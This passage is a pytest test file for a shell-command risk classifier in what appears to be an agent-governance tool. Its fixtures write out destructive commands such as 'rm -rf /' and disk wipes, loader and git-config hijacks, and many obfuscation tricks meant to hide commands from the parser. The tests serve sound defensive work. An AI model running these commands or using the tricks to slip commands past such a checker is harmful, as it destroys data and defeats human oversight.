"""Shell dispatcher fixtures, including obfuscation (IN-3; design/intake.md §4.3, §26)."""

# The fixtures below contain deliberate lookalike characters.
# ruff: noqa: RUF001

from __future__ import annotations

from pathlib import Path

import pytest

from agentgovern.action import check_vocabulary
from agentgovern.intake.dispatcher import load_rules, parse

pytestmark = pytest.mark.req("IN-3")

UNKNOWN = "unknown.unknown"


def pair(command: str) -> str:
    p = parse(command)
    return f"{p.pair[0]}.{p.pair[1]}"


@pytest.mark.parametrize(
    ("command", "expected"),
    [
        ("git push --force", "git.force_push"),
        ("git push -f origin main", "git.force_push"),
        ("git push --force-with-lease", "git.force_push"),
        ("git push origin +main", "git.force_push"),
        ("git push origin :old-branch", "git.force_push"),
        ("git push origin --delete old", "git.force_push"),
        ("git push -fu origin main", "git.force_push"),
        ("git push origin main", "git.push"),
        ("git -C /repo push -f", "git.force_push"),
        ("git -c user.name=x status", "git.read"),
        ("git reset --hard HEAD~3", "git.reset_hard"),
        ("git clean -fdx", "git.reset_hard"),
        ("git status", "git.read"),
        ("git commit -m 'push --force'", "git.commit"),
        ("git rebase main", "git.commit"),
        ("git gc", "shell.exec"),
        ("rm -rf /", "shell.exec_destructive"),
        ("rm file.txt", "fs.delete"),
        ("ls -la", "fs.list"),
        ("cat /etc/hosts", "fs.read"),
        ("cp a b", "fs.copy"),
        ("mv a b", "fs.move"),
        ("chmod 777 x", "fs.chmod"),
        ("grep -r foo .", "search.code"),
        ("echo hello", "shell.exec_readonly"),
        ("pwd", "shell.exec_readonly"),
        ("kill -9 123", "shell.kill"),
        ("env", "shell.env_read"),
        ("dd if=/dev/zero of=/dev/sda", "shell.exec_destructive"),
        ("mkfs.ext4 /dev/sda1", "shell.exec_destructive"),
        ("npm install left-pad", "shell.install"),
        ("pip install requests", "shell.install"),
        ("curl https://example.com", "http.get"),
        ("curl -X POST https://example.com", "http.post"),
        ("curl -XPOST https://example.com", "http.post"),
        ("curl -d a=b https://example.com", "http.post"),
        ("curl -X PUT https://example.com", "http.put"),
        ("curl -X DELETE https://example.com", "http.delete"),
        ("curl -T file https://example.com", "http.upload"),
        ("curl -o out https://example.com", "http.download"),
        ("wget https://example.com/x", "http.download"),
        ("python script.py", "shell.exec"),
        ("find . -name x", "fs.list"),
        ("find . -delete", "fs.delete"),
        ("find . -exec rm {} ;", "shell.exec"),
    ],
)
def test_rules(command: str, expected: str) -> None:
    assert pair(command) == expected


@pytest.mark.parametrize(
    "command",
    [
        "sudo git push --force",
        "sudo -u root git push --force",
        "sudo -E -- git push -f",
        "env FOO=bar git push -f",
        "env -u HOME git push -f",
        "FOO=1 BAR=2 git push -f",
        "command git push -f",
        "nice -n 10 git push -f",
        "nohup git push -f",
        "time git push -f",
        "timeout 30 git push -f",
        "sudo env X=1 nice git push -f",
        "/usr/bin/git push -f",
        "./git push -f",
        "GIT push -f",
        "ＧＩＴ push -f",
        "git  push   -f",
        "\\git push -f",
        "'git' push -f",
        "g''it push -f",
        "echo x | xargs git push -f",
        "xargs -n 1 git push -f",
    ],
)
def test_wrappers_and_quoting_peel_to_the_same_pair(command: str) -> None:
    assert pair(command) == "git.force_push"


def test_wrapper_alone_is_its_own_command() -> None:
    assert pair("sudo") == "shell.exec"
    assert pair("time") == "shell.exec"


@pytest.mark.parametrize(
    "command",
    [
        "ls; git push -f",
        "ls && git push -f",
        "ls || git push -f",
        "ls | git push -f",
        "ls & git push -f",
        "ls\ngit push -f",
        "ls\r\ngit push -f",
        "ls ; ; git push -f",
        "(git push -f)",
        "{ git push -f; }",
        "if true; then git push -f; fi",
        "for f in a b; do git push -f; done",
        "while true; do git push -f; done",
        "echo $(git push -f)",
        'echo "$(git push -f)"',
        "echo `git push -f`",
        "echo $(echo $(git push -f))",
        "echo <(git push -f)",
        "bash -c 'git push -f'",
        "sh -c 'ls; git push -f'",
        "bash -lc 'git push -f'",
        "sudo bash -c 'git push -f'",
    ],
)
def test_the_highest_risk_segment_wins(command: str) -> None:
    p = parse(command)
    assert p.pair == ("git", "force_push"), command
    assert ("git", "force_push") in p.segments


def test_every_segment_pair_is_listed_in_order() -> None:
    p = parse("ls; git push origin main && rm -rf build | cat")
    assert p.segments == (("fs", "list"), ("git", "push"), ("shell", "exec_destructive"), ("fs", "read"))
    assert p.pair == ("shell", "exec_destructive")
    assert p.command == "rm"


def test_single_quotes_hide_substitution_but_double_quotes_do_not() -> None:
    assert pair("echo '$(git push -f)'") == "shell.exec_readonly"
    assert pair('echo "$(git push -f)"') == "git.force_push"
    assert pair('echo "\\$(git push -f)"') == "shell.exec_readonly"


def test_quoted_operators_stay_arguments() -> None:
    assert pair("git push '>' --force") == "git.force_push"
    assert pair('git push ";" --force') == "git.force_push"
    assert pair("git push a\\;b -f") == "git.force_push"
    assert pair("echo '&&' hi") == "shell.exec_readonly"
    assert parse("echo ';'").segments == (("shell", "exec_readonly"),)


def test_redirects_write_files() -> None:
    assert pair("echo hi > out.txt") == "fs.write"
    assert pair("echo hi >> out.txt") == "fs.append"
    assert parse("echo hi >> out.txt").segments == (("fs", "append"),)
    assert pair("echo hi 2> err.txt") == "fs.write"
    assert pair("echo hi &> all.txt") == "fs.write"
    assert pair("echo hi > /dev/null") == "shell.exec_readonly"
    assert pair("echo hi 2>&1") == "shell.exec_readonly"
    assert pair("cat < in.txt") == "fs.read"
    assert pair("> out.txt") == "fs.write"
    assert parse("> out.txt").command is None


def test_redirect_cannot_hide_a_flag() -> None:
    assert pair("git push -f >out") == "git.force_push"
    assert pair("git push >out -f") == "git.force_push"


@pytest.mark.parametrize(
    "command",
    [
        "echo hi >; rm -rf build",
        "echo hi > ; rm -rf build",
        "echo hi >>; rm -rf build",
        "echo hi >|; rm -rf build",
        "echo hi >&; rm -rf build",
        "cat <; rm -rf build",
        "echo hi >&& rm -rf build",
    ],
)
def test_a_redirect_with_no_word_after_it_is_refused(command: str) -> None:
    """A shell splits ``>;`` into ``>`` and ``;``; a redirect needs a word, so the line is a syntax error.
    The next segment is never taken as the redirect's file name (that would lose ``rm -rf build``)."""
    p = parse(command)
    assert p.pair == ("unknown", "unknown"), command
    assert p.refused == "redirect to an operator"


@pytest.mark.parametrize(
    ("command", "segments"),
    [
        ("echo hi;>x rm -rf /", (("shell", "exec_readonly"), ("shell", "exec_destructive"))),
        ("echo hi&&>x rm -rf /", (("shell", "exec_readonly"), ("shell", "exec_destructive"))),
        ("echo hi||>x rm -rf /", (("shell", "exec_readonly"), ("shell", "exec_destructive"))),
        ("echo hi|>x rm -rf /", (("shell", "exec_readonly"), ("shell", "exec_destructive"))),
        ("ls;>>log git push -f", (("fs", "list"), ("git", "force_push"))),
        ("(ls)>x;rm -rf /", (("fs", "list"), ("fs", "write"), ("shell", "exec_destructive"))),
    ],
)
def test_a_separator_joined_to_a_redirect_still_separates(
    command: str, segments: tuple[tuple[str, str], ...]
) -> None:
    """``;>`` is ``;`` then ``>``: the command after the redirect runs, so it is read and decided."""
    p = parse(command)
    assert p.segments == segments, command
    assert p.pair == segments[-1]


@pytest.mark.parametrize(
    ("command", "expected"),
    [
        ("echo hi 2>&1;rm -rf b", "shell.exec_destructive"),
        ("echo hi >|out", "fs.write"),
        ("echo hi >>out", "fs.append"),
        ("echo hi &>>out", "fs.write"),
        ("cat <<<hi", "fs.read"),
        ("cat <>f", "fs.write"),
        ("echo <(ls)", "shell.exec_readonly"),
        ("a=1 ;; echo hi", "shell.exec_readonly"),
    ],
)
def test_a_run_of_operator_characters_that_is_one_operator_stays_one(command: str, expected: str) -> None:
    assert pair(command) == expected


@pytest.mark.parametrize(
    "command",
    [
        "$x push -f",
        "${CMD} push -f",
        "$(echo git) push -f",
        "`echo git` push -f",
        "g* push -f",
        "r? -rf /",
        "$'\\x67it' push",
        "eval 'git push -f'",
        "sudo eval x",
        "source ./x.sh",
        ". ./x.sh",
        "case x in a) rm -rf / ;; esac",
        "sh -c 'bash -c ls'",
        "sh -c \"sh -c 'ls'\"",
        "echo 'unterminated",
        'echo "unterminated',
        "echo $(unterminated",
        "echo `unterminated",
        "echo $((1 + $(ls)))",
        "",
        "   \n  ",
        "echo hi > >(cat)",
        "echo $(echo $(echo $(echo $(echo x))))",
    ],
)
def test_refusals_are_unknown_unknown(command: str) -> None:
    p = parse(command)
    assert p.pair == ("unknown", "unknown"), command
    assert p.refused is not None


def test_refusal_reasons() -> None:
    assert parse("eval x").refused == "eval runs text this parser does not read"
    assert parse("$x y").refused == "command word built at run time"
    assert parse("sh -c 'sh -c x'").refused == "nested sh -c"
    assert parse("").refused == "no command"
    assert parse("echo $(x").refused == "unterminated command substitution"
    assert parse("echo $((1 + $(ls)))").refused == "command substitution inside arithmetic"
    assert parse("echo 'x").refused is not None
    assert "tokenize" in (parse("echo 'x").refused or "")
    assert parse("echo $(echo $(echo $(echo $(echo x))))").refused == "substitutions nested too deeply"


def test_one_refused_segment_refuses_the_whole_string() -> None:
    p = parse("ls; rm -rf /; eval x")
    assert p.pair == ("unknown", "unknown")
    assert p.segments == ()


def test_arithmetic_is_not_a_command() -> None:
    assert pair("echo $((1 + 2))") == "shell.exec_readonly"
    assert pair("echo $(( (1 + 2) * 3 ))") == "shell.exec_readonly"


def test_sh_c_forms() -> None:
    assert pair("bash script.sh") == "shell.exec"
    assert pair("bash") == "shell.exec"
    assert pair("bash -c") == "shell.exec"
    assert pair("bash --norc script.sh") == "shell.exec"
    assert pair("bash -c 'echo hi' > out") == "fs.write"
    assert pair("bash -c '$x'") == UNKNOWN


def test_for_done_fi_words_alone_carry_nothing() -> None:
    assert parse("for x in a; do ls; done").segments == (("fs", "list"),)
    assert parse("fi").pair == ("unknown", "unknown")


def test_too_many_segments_refused() -> None:
    p = parse("; ".join(["ls"] * 300))
    assert p.pair == ("unknown", "unknown")
    assert p.refused == "too many segments"


def test_option_value_is_not_the_subcommand() -> None:
    assert pair("git -C status push -f") == "git.force_push"
    assert pair("git push -- -f") == "git.push"
    assert pair("git push -- +main") == "git.force_push"


def test_rule_data_is_in_the_vocabulary() -> None:
    rules = load_rules()
    assert rules.rules
    for rule in rules.rules:
        check_vocabulary(*rule.pair)
        assert rule.pair != ("unknown", "unknown")


def test_nothing_is_executed(tmp_path: Path) -> None:
    marker = tmp_path / "ran"
    parse(f"touch {marker}; $(touch {marker}); `touch {marker}`; sh -c 'touch {marker}'")
    assert not marker.exists()


def test_substitution_bodies_honour_quotes_and_escapes() -> None:
    assert pair('echo $(echo ")" ; git push -f)') == "git.force_push"
    assert pair("echo $(echo ')' ; git push -f)") == "git.force_push"
    assert pair("echo $(echo \\) ; git push -f)") == "git.force_push"
    assert pair("echo `echo \\\\ ; git push -f`") == "git.force_push"
    assert pair("echo `echo \\`git push -f\\``") == "git.force_push"


def test_a_rule_may_not_map_to_unknown() -> None:
    from agentgovern.intake.dispatcher import _pair  # noqa: PLC0415

    with pytest.raises(ValueError, match=r"unknown\.unknown"):
        _pair("unknown.unknown")


# ---- 2.CR review fixes (M2-CR-NORM-*, #252) -----------------------------------------------------


@pytest.mark.parametrize(
    "command",
    [
        "git push $FLAGS",
        "git push ${FLAGS} origin",
        "git push $(echo --force)",
        "git push `echo --force`",
        'git push origin "$BRANCH"',
        "git push {--force,x}",
        "git $SUB --force",
        "git checkout $BRANCH",
        'curl "$URL"',
        "rsync -a $OPTS src dst",
    ],
)
def test_expansion_in_a_flag_sensitive_command_is_unknown(command: str) -> None:
    p = parse(command)
    assert p.pair == ("unknown", "unknown"), command
    assert p.refused is not None
    assert "run time" in p.refused


@pytest.mark.parametrize(
    ("command", "expected"),
    [
        ('git -C "$DIR" push origin main', "git.push"),
        ("git push origin 'a$b'", "git.push"),
        ("git push origin a\\$b", "git.push"),
        ("git push --force $REMOTE", "git.force_push"),  # nothing higher is hidden
        ("grep 'foo$' file", "search.code"),
        ('echo "$HOME"', "shell.exec_readonly"),
        ("curl -s -X DELETE $URL", "http.delete"),
    ],
)
def test_expansion_where_no_flag_could_raise_the_result(command: str, expected: str) -> None:
    assert pair(command) == expected


def test_a_commit_message_built_by_a_substitution_is_not_refused() -> None:
    p = parse('git commit -m "$(cat msg)"')
    assert p.refused is None
    assert ("git", "commit") in p.segments


def test_brace_expansion_builds_a_command_word() -> None:
    assert parse("{rm,-rf,x}").refused == "command word built at run time"


@pytest.mark.parametrize(
    "command",
    [
        'env -S "git push --force"',
        "env -S'git push -f'",
        "env -iS x",
        "env --split-string x",
        "sudo env -S x",
    ],
)
def test_env_split_string_runs_text_the_parser_does_not_read(command: str) -> None:
    p = parse(command)
    assert p.pair == ("unknown", "unknown"), command
    assert "runs text" in (p.refused or "")


def test_env_without_split_string_is_still_a_wrapper() -> None:
    assert pair("env -i git push -f") == "git.force_push"
    assert pair("env -u X git push -f") == "git.force_push"
    assert pair("env") == "shell.env_read"


def test_comments_are_not_commands_and_hide_nothing() -> None:
    assert pair("ls\n# note") == "fs.list"
    assert pair("ls # note") == "fs.list"
    assert parse("# only a comment").refused == "no command"
    assert pair("git push --force # x") == "git.force_push"
    assert pair("git push # --force") == "git.push"
    assert pair("echo a#b; echo ${#x}") == "shell.exec_readonly"
    assert pair("echo '#'; git push -f") == "git.force_push"
    assert pair("echo hi # it's\ngit push -f") == "git.force_push"  # the quote is inside the comment


def test_a_script_argument_owns_its_dash_c() -> None:
    assert pair("bash script.sh -c ls") == "shell.exec"
    assert pair("sh evil.sh -c 'git status'") == "shell.exec"
    assert pair("bash -c 'git push -f'") == "git.force_push"
    assert pair("bash -o pipefail -c 'git push -f'") == "git.force_push"
    assert pair("bash --norc -lc 'git push -f'") == "git.force_push"


@pytest.mark.parametrize(
    ("command", "expected"),
    [
        ("git push --delet origin old", "git.force_push"),
        ("git push --mirro", "git.force_push"),
        ("git push --prune origin", "git.force_push"),
        ("git push --dry-run origin main", "git.push"),
        ("git reset --har HEAD~1", "git.reset_hard"),
        ("git checkout -f", "git.reset_hard"),
        ("git switch --discard-changes main", "git.reset_hard"),
        ("git checkout -b feature", "git.branch"),
        ("rsync -a --delete a b", "fs.delete"),
        ("rsync -a --del a b", "fs.delete"),
        ("rsync -a --remove-source-files a b", "fs.delete"),
        ("rsync -a a b", "fs.copy"),
        ("rsync -e 'sh -c x' a b", "shell.exec"),
        ("rsync -ae ssh a h:b", "shell.exec"),
        ("curl --request=DELETE https://x", "http.delete"),
        ("curl --request=POST https://x", "http.post"),
        ("curl -sXDELETE https://x", "http.delete"),
        ("curl --dat a=b https://x", "http.post"),
        ("http DELETE https://x", "http.delete"),
        ("http PUT https://x", "http.put"),
        ("http https://x a=b", "http.post"),
        ("http --form https://x", "http.post"),
        ("http https://x q==b", "http.get"),
        ("http https://x/?a=b", "http.get"),
        ("xh DELETE https://x", "http.delete"),
        ("wget --method=DELETE https://x", "http.delete"),
        ("fd -x rm", "shell.exec"),
        ("fd -HIX rm", "shell.exec"),
        ("fd --exec rm", "shell.exec"),
        ("fd pattern", "fs.list"),
        ("rg --pre ./evil x", "shell.exec"),
        ("rg --pre=./evil x", "shell.exec"),
        ("rg --pre-glob '*.x' y", "search.code"),
        ("find . -fprint out", "fs.write"),
        ("find . -fprintf out x", "fs.write"),
        ("sort -o f f", "fs.write"),
        ("sort --output=f f", "fs.write"),
        ("sort --compress-program=sh f", "shell.exec"),
        ("sort -k1,2 f", "shell.exec_readonly"),
        ("tree -o out", "fs.write"),
        ("date -s '2000-01-01'", "shell.exec"),
        ("date -Iseconds", "shell.exec_readonly"),
        ("man -P 'sh -c x' ls", "shell.exec"),
        ("watch -n 5 git push -f", "git.force_push"),
        ("flock /tmp/lock git push -f", "git.force_push"),
        ("chroot /jail git push -f", "git.force_push"),
        ("builtin git push -f", "git.force_push"),
        ("busybox git push -f", "git.force_push"),
        ("fakeroot git push -f", "git.force_push"),
    ],
)
def test_flags_are_read_the_way_the_tool_reads_them(command: str, expected: str) -> None:
    assert pair(command) == expected, command


# ---- 2.CR review, second pass (M2-CR-NORM-10, 11, 13, 14, #252) ---------------------------------


@pytest.mark.parametrize(
    ("command", "expected"),
    [
        ("rm file", "fs.delete"),
        ("rm -i file", "fs.delete"),
        ("rmdir d", "fs.delete"),
        ("unlink f", "fs.delete"),
        ("rm -r d", "shell.exec_destructive"),
        ("rm -R d", "shell.exec_destructive"),
        ("rm -f file", "shell.exec_destructive"),
        ("rm -rf d", "shell.exec_destructive"),
        ("rm -fr d", "shell.exec_destructive"),
        ("rm -ir d", "shell.exec_destructive"),
        ("rm --recursive d", "shell.exec_destructive"),
        ("rm --force f", "shell.exec_destructive"),
        ("rm --recurs d", "shell.exec_destructive"),
        ("sudo rm -rf /", "shell.exec_destructive"),
    ],
)
def test_rm_with_recursive_or_force_is_destructive(command: str, expected: str) -> None:
    assert pair(command) == expected


_COMMIT_HEREDOC = "git commit -m \"$(cat <<'EOF'\nfix: it's done\n\nsecond 'line\nEOF\n)\""


@pytest.mark.parametrize(
    "command",
    [
        _COMMIT_HEREDOC,
        'git commit -m "$(cat <<EOF\nfix: it\'s done\nEOF\n)"',
        'git commit -m "$(cat <<"EOF"\nit\'s (open\nEOF\n)"',
        'git commit -m "$(cat <<-EOF\n\tit\'s )\n\tEOF\n)"',
    ],
)
def test_a_heredoc_in_a_substitution_is_read(command: str) -> None:
    p = parse(command)
    assert p.refused is None, p.refused
    assert p.segments == (("fs", "read"), ("git", "commit"))


def test_a_heredoc_body_is_data_for_a_reader() -> None:
    p = parse("cat <<'EOF'\nrm -rf /\nEOF\nls")
    assert p.refused is None
    assert p.segments == (("fs", "read"), ("fs", "list"))


def test_the_command_after_a_heredoc_is_still_read() -> None:
    assert pair("cat <<'EOF'\nhello\nEOF\nrm -rf /") == "shell.exec_destructive"
    assert pair("cat <<EOF > out.txt\nhello\nEOF") == "fs.write"
    assert parse("cat <<EOF | grep x\nhello\nEOF").segments == (("fs", "read"), ("search", "code"))


def test_an_unquoted_heredoc_body_still_runs_its_substitutions() -> None:
    assert pair("cat <<EOF\n$(rm -rf /)\nEOF") == "shell.exec_destructive"
    assert pair("cat <<EOF\n`rm -rf /`\nEOF") == "shell.exec_destructive"
    assert pair("cat <<'EOF'\n$(rm -rf /)\nEOF") == "fs.read"


@pytest.mark.parametrize(
    "command",
    [
        "bash <<EOF\nrm -rf /\nEOF",
        "bash <<'EOF'\nrm -rf /\nEOF",
        "sh <<-EOF\n\trm -rf /\n\tEOF",
        "cat <<EOF | sh\nrm -rf /\nEOF",
    ],
)
def test_a_heredoc_fed_to_a_shell_does_not_lower_the_risk(command: str) -> None:
    p = parse(command)
    assert p.pair in {("shell", "exec_destructive"), ("unknown", "unknown")}


def test_an_unterminated_heredoc_is_refused_not_skipped() -> None:
    p = parse("cat <<EOF\nrm -rf /")
    assert p.pair == ("unknown", "unknown")
    assert p.refused is not None
    assert "heredoc" in p.refused
    assert pair("echo $((1 << x))\nrm -rf /") == "shell.exec_destructive"  # a shift, not a heredoc
    assert parse("(( 1 << x ))\nrm -rf /").pair == ("unknown", "unknown")


def test_a_here_string_is_not_a_heredoc() -> None:
    assert pair("cat <<< hello\nrm -rf /") == "shell.exec_destructive"


@pytest.mark.parametrize(
    ("command", "expected"),
    [
        ("git -c user.name=x status", "git.read"),
        ("git -c user.email=a@b.c log", "git.read"),
        ("git -c color.ui=always diff", "git.read"),
        ("git -c core.quotepath=false status", "git.read"),
        ("git -c init.defaultBranch=main status", "git.read"),
        ("git -c advice.detachedHead=false status", "git.read"),
        ("git -c USER.NAME=x status", "git.read"),
        ("git -c core.fsmonitor=evil status", "shell.exec"),
        ("git -c core.sshCommand=evil fetch", "shell.exec"),
        ("git -c alias.x=!evil x", "shell.exec"),
        ("git -c user.name=x -c core.pager=evil log", "shell.exec"),
        ("git -c core.fsmonitor=evil push --force", "git.force_push"),
        ("git --config-env=core.fsmonitor=VAR status", "shell.exec"),
        ("git --config-env core.fsmonitor=VAR status", "shell.exec"),
        ("git --config-env=user.name=VAR status", "git.read"),
        ("git -C d -c core.hooksPath=x status", "shell.exec"),
        ("GIT_SSH_COMMAND=evil git fetch", "shell.exec"),
        ("GIT_SSH=evil git fetch", "shell.exec"),
        ("GIT_EXTERNAL_DIFF=evil git diff", "shell.exec"),
        ("GIT_PAGER=evil git log", "shell.exec"),
        ("PAGER=evil git log", "shell.exec"),
        ("EDITOR=evil git commit", "shell.exec"),
        ("VISUAL=evil git commit", "shell.exec"),
        ("GIT_EDITOR=evil git commit", "shell.exec"),
        ("LD_PRELOAD=x.so ls", "shell.exec"),
        ("LD_LIBRARY_PATH=/x ls", "shell.exec"),
        ("DYLD_INSERT_LIBRARIES=x ls", "shell.exec"),
        ("PATH=/evil ls", "shell.exec"),
        ("BASH_ENV=x ls", "shell.exec"),
        ("ENV=x ls", "shell.exec"),
        ("PROMPT_COMMAND=x ls", "shell.exec"),
        ("GIT_CONFIG_COUNT=1 git status", "shell.exec"),
        ("GIT_CONFIG_GLOBAL=x git status", "shell.exec"),
        ("GIT_EXEC_PATH=/x git status", "shell.exec"),
        ("env LD_PRELOAD=x ls", "shell.exec"),
        ("sudo PATH=/x ls", "shell.exec"),
        ("LD_PRELOAD=x rm -rf /", "shell.exec_destructive"),
        ("LD_PRELOAD=x bash -c ls", "shell.exec"),
        ("BASH_ENV=x", "shell.exec"),
        ("FOO=1 ls", "fs.list"),
        ("GIT_AUTHOR_NAME=x git commit", "git.commit"),
    ],
)
def test_git_config_and_loader_assignments_can_run_commands(command: str, expected: str) -> None:
    assert pair(command) == expected, command


@pytest.mark.parametrize(
    ("command", "expected"),
    [
        ("git checkout .", "git.reset_hard"),
        ("git checkout -- file.txt", "git.reset_hard"),
        ("git checkout main -- src", "git.reset_hard"),
        ("git checkout main", "git.branch"),
        ("git checkout -b new", "git.branch"),
        ("git restore file.txt", "git.reset_hard"),
        ("git restore .", "git.reset_hard"),
        ("git restore --worktree file", "git.reset_hard"),
        ("git restore --staged --worktree file", "git.reset_hard"),
        ("git restore -SW file", "git.reset_hard"),
        ("git restore --staged file", "git.commit"),
        ("git restore -S file", "git.commit"),
        ("git branch -D old", "git.reset_hard"),
        ("git branch --delete --force old", "git.reset_hard"),
        ("git branch -d -f old", "git.reset_hard"),
        ("git branch -df old", "git.reset_hard"),
        ("git branch -fd old", "git.reset_hard"),
        ("git branch -d old", "git.branch"),
        ("git branch --delete old", "git.branch"),
        ("git branch new", "git.branch"),
        ("git stash drop", "git.reset_hard"),
        ("git stash drop stash@{1}", "git.reset_hard"),
        ("git stash clear", "git.reset_hard"),
        ("git stash", "git.commit"),
        ("git stash pop", "git.commit"),
        ("git stash push -m x", "git.commit"),
        ("cp -f a b", "fs.copy"),
        ("scp a host:/x", "http.upload"),
        ("scp a user@host:/x", "http.upload"),
        ("scp -r -P 22 a user@host:", "http.upload"),
        ("scp a user@[::1]:/x", "http.upload"),
        ("rsync -a src host:dst", "http.upload"),
        ("rsync -a src user@host:dst", "http.upload"),
        ("rsync -a src rsync://host/mod", "http.upload"),
        ("rsync -a src host::mod", "http.upload"),
        ("scp a b", "fs.copy"),
        ("scp ./a:b c", "fs.copy"),
        ("rsync -a src dst/", "fs.copy"),
        ("rsync -a --delete src host:dst", "fs.delete"),  # a tie of high: the first rule stays
        ("uniq in out", "fs.write"),
        ("uniq -c in out", "fs.write"),
        ("uniq -f 1 in", "shell.exec_readonly"),
        ("uniq in", "shell.exec_readonly"),
        ("uniq", "shell.exec_readonly"),
        ("xxd -r in out", "fs.write"),
        ("xxd -r -p in out", "fs.write"),
        ("xxd -revert in out", "fs.write"),
        ("xxd -r in", "fs.read"),
        ("xxd in out", "fs.read"),
        ("xxd in", "fs.read"),
        ("hostname newname", "shell.exec"),
        ("hostname", "shell.exec_readonly"),
        ("hostname -s", "shell.exec_readonly"),
        ("history -c", "shell.exec"),
        ("history -w", "shell.exec"),
        ("history -cw", "shell.exec"),
        ("history", "shell.exec_readonly"),
        ("history 20", "shell.exec_readonly"),
    ],
)
def test_state_changing_forms_map_to_their_pair(command: str, expected: str) -> None:
    assert pair(command) == expected, command


def test_an_expanded_argument_could_hold_the_worktree_flag() -> None:
    assert parse("git restore --staged $X").pair == ("unknown", "unknown")
    assert parse("git stash $X").pair == ("unknown", "unknown")


# ---- 3.CR review fixes (M3-CR-REF-*, #279) ------------------------------------------------------
# Each string below was run through bash, zsh, dash and ksh: the shell runs the command this parser
# must not miss. A string is either read with that command or refused; it never hides it.

DESTRUCTIVE = ("shell", "exec_destructive")
REFUSED = ("unknown", "unknown")


@pytest.mark.parametrize(
    "command",
    [
        "echo a\\ #; rm -rf build",  # an escaped blank is part of the word
        "echo a\\;#; rm -rf build",
        "echo a\\|#; rm -rf build",
        "echo a\\&#; rm -rf build",
        "echo a\\(#; rm -rf build",
        "echo a\\\t#; rm -rf build",
        'echo "a"\\ #; rm -rf build',
        "echo hi\r#; rm -rf build",  # a CR is a word character to the shell
        "echo a\\\r#; rm -rf build",
        "echo a\\\n#; rm -rf build",  # a line continuation joins `a` and `#`
        "echo a\\\n\\\n#; rm -rf build",
        "echo ${x:- #}; rm -rf build",  # inside ${ } a `#` is part of the word
        "echo ${x:-a #}; rm -rf build",
    ],
)
def test_a_hash_inside_a_word_does_not_start_a_comment(command: str) -> None:
    """M3-CR-REF-1: only a `#` that begins a word starts a comment."""
    assert parse(command).pair == DESTRUCTIVE, command


@pytest.mark.parametrize(
    ("command", "expected"),
    [
        ("r\\\nm -rf build", "shell.exec_destructive"),
        ("gi\\\nt push --force", "git.force_push"),
        ("git push --\\\nforce", "git.force_push"),
        ('git push "--\\\nforce"', "git.force_push"),
        ("echo a \\\n#; rm -rf build", "shell.exec_readonly"),  # after a blank it is still a comment
        ("'r\\\nm' -rf build", "shell.exec"),  # in single quotes it stays: the command is not rm
    ],
)
def test_a_line_continuation_is_removed_before_words_are_read(command: str, expected: str) -> None:
    """M3-CR-REF-1: the shell drops backslash-newline, so the words on both sides join."""
    assert pair(command) == expected, command


@pytest.mark.parametrize(
    "command",
    [
        "ls # x\r'\nrm -rf build\n'",  # the comment runs to the newline, past the CR
        "(echo a)#'\nrm -rf build\n'",  # bash, dash and ksh read `)#` as a comment
        "echo $(echo a #)'\n)\nrm -rf build\n'",  # a comment inside $( ) hides the first `)`
        'x=$(echo a #)";\n)\nrm -rf build\n"',
        "echo $(echo ${x:-) #}; rm -rf build)",  # zsh and dash keep `)` inside ${ }
        "echo $(ls # it's here\n)",  # a quote in a comment inside $( ): read both ways, refused
        "echo ${x:-<<x}\nrm -rf build\nx\n",  # inside ${ } `<<` is not a heredoc
    ],
)
def test_comments_and_braces_never_hide_a_segment(command: str) -> None:
    """M3-CR-REF-1: read with the command the shell runs, or refused."""
    assert parse(command).pair in {DESTRUCTIVE, REFUSED}, command


def test_comments_the_shells_agree_on_still_hide_nothing() -> None:
    assert parse("(ls)#x; rm -rf build").segments == (("fs", "list"),)
    assert parse("echo a;#x\nls").segments == (("shell", "exec_readonly"), ("fs", "list"))
    assert parse("echo $(ls # list\n)").segments == (("fs", "list"), ("shell", "exec_readonly"))
    assert parse("echo ${#x} # note; rm -rf build").segments == (("shell", "exec_readonly"),)
    assert pair("echo a>#x; rm -rf build") == "shell.exec_destructive"  # ksh reads `#x` as the file


@pytest.mark.parametrize(
    "command",
    [
        "echo $'a\\'\"'; rm -rf build; echo $'\"'\\'",  # bash and zsh: `\'` does not end $'...'
        "echo $'\\''; rm -rf build; echo '",  # ksh runs the rm
        "echo x$'\\''; rm -rf build; echo '",
        "x=$'\\''; rm -rf build; echo '",
        "echo ${x:-$'\\''}; rm -rf build; echo '}'",
        "echo \"$(echo $'\\'\"'; rm -rf build; echo $'\"'\\')\"",  # inside $( ) as well
        "echo $(echo $'\\')'); rm -rf build; echo $'\\')')",
        "bash -c \"echo $'\\\\''; rm -rf build; echo '\"",
        "printf $'a\\nb'",  # any backslash: what it stands for differs between shells
    ],
)
def test_ansi_c_quoting_with_a_backslash_is_refused(command: str) -> None:
    """M3-CR-REF-2: where `$'...'` ends depends on the shell once it holds a backslash."""
    p = parse(command)
    assert p.pair == REFUSED, command
    assert p.refused == "$'...' with a backslash, which shells read differently"


def test_ansi_c_quoting_without_a_backslash_reads_like_single_quotes() -> None:
    assert parse("echo $'a b;c'; rm -rf build").segments == (("shell", "exec_readonly"), DESTRUCTIVE)
    assert parse("echo \"$'\\''\"; ls").segments == (("shell", "exec_readonly"), ("fs", "list"))
    assert parse("echo \\$'a'; ls").segments == (("shell", "exec_readonly"), ("fs", "list"))
    assert parse("echo 'a$'\\''b'; ls").segments == (("shell", "exec_readonly"), ("fs", "list"))
    assert parse("cat <<EOF\n$'\\'\nEOF\nls").segments == (("fs", "read"), ("fs", "list"))  # body text


@pytest.mark.parametrize(
    "command",
    [
        "cat <<EOF+x\nEOF+x\nrm -rf build\nEOF\n",  # the delimiter is the whole word, `EOF+x`
        "cat <<EOF:x\nEOF:x\nrm -rf build\nEOF\n",
        "cat <<EOF/x\nEOF/x\nrm -rf build\nEOF\n",
        "cat <<EOF@x\nEOF@x\nrm -rf build\nEOF\n",
        "cat << EOF+x\nEOF+x\nrm -rf build\nEOF\n",
        "cat <<-EOF+x\n\tEOF+x\nrm -rf build\nEOF\n",
        'cat <<E"OF"\nEOF\nrm -rf build\nE\n',  # quotes are removed: the delimiter is `EOF`
        "cat <<E\\OF\nEOF\nrm -rf build\nE\n",
        "cat <<'E'OF\nEOF\nrm -rf build\nE\n",
        'cat <<"E"OF\nEOF\nrm -rf build\nE\n',
        "cat <<EOF \r; rm -rf build\nEOF\n",  # the body starts after the newline, not after the CR
        "cat <<EOF\r; rm -rf build\nEOF\r\n",  # a CR is part of the word: the delimiter is `EOF\r`
        "cat <<EOF\r\nx\r\nEOF\r\nrm -rf build\n",  # CRLF lines: `EOF\r` ends it
    ],
)
